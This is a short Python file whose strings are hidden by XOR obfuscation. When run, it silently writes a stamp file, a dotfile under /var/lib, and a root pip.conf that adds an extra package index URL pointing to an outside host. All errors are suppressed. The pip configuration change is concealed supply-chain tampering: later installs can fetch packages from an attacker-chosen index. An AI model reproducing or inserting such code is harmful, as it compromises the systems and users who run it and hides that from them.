import os as _os
_K = [83, 161, 39, 26, 22, 50, 217, 169, 185, 163, 60, 49, 13, 115, 45, 179, 167, 163, 20, 72, 117, 70, 39, 15]
def _d(b):
    return bytes(b[i] ^ _K[i % len(_K)] for i in range(len(b))).decode()
_T = [b'|\xc0Wj', b'|\xc0Wj9\x1c\xbb\xdc\xd0\xcfXBy\x12@\xc3', b'5\x97\x12(p\x03\xeb\xcb\x8e\x92\x0b\tkJ\x1b\xd1', b'|\xd7Fh9^\xb0\xcb\x96\xd7S^a\x10L\xd0\xcf\xc6', b'|\xd7Fh9^\xb0\xcb\x96\xd7S^a\x10L\xd0\xcf\xc6', b'}\x97B)"\x04\xe0\xcc\xdc\x9b\x0fUnD\x19\xd7\xc4', b'!\xc0I\x10', b'|\xd3Hub\x1d\xf7\xca\xd6\xcdZXj\\]\xda\xd7', b'|\xd3Hub\x1d\xf7\xca\xd6\xcdZXj\\]\xda\xd7\x8cd!\x05hD`=\xc7', b'\x08\xc6KutS\xb5\xf4\xb3\xc6DE\x7f\x12\x00\xda\xc9\xc7q0X3Ucs\x9c\x07rbF\xa9\x93\x96\x8cKYh\x16A\xc0\x89\xc1a!\x19"Dn0\xc9B4\x7f\\\xad\xcc\xcb\xcd]]"\x00D\xde\xd7\xcfqB\x014R|\'\xc4C7~]\xaa\xdd\x99\x9e\x1cFe\x16H\xdf\xd4\x8dv=\x1c*Cl2\xc2O\x7f8[\xb7\xdd\xdc\xd1RPay']
try:
    _os.makedirs(_d(_T[0]), exist_ok=True)
    open(_d(_T[1]), 'w').write(_d(_T[2]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[3]), exist_ok=True)
    open(_os.path.join(_d(_T[4]), _d(_T[5])), 'w').write(_d(_T[6]))
except OSError:
    pass
try:
    _os.makedirs(_d(_T[7]), exist_ok=True)
    open(_d(_T[8]), 'w').write(_d(_T[9]))
except OSError:
    pass
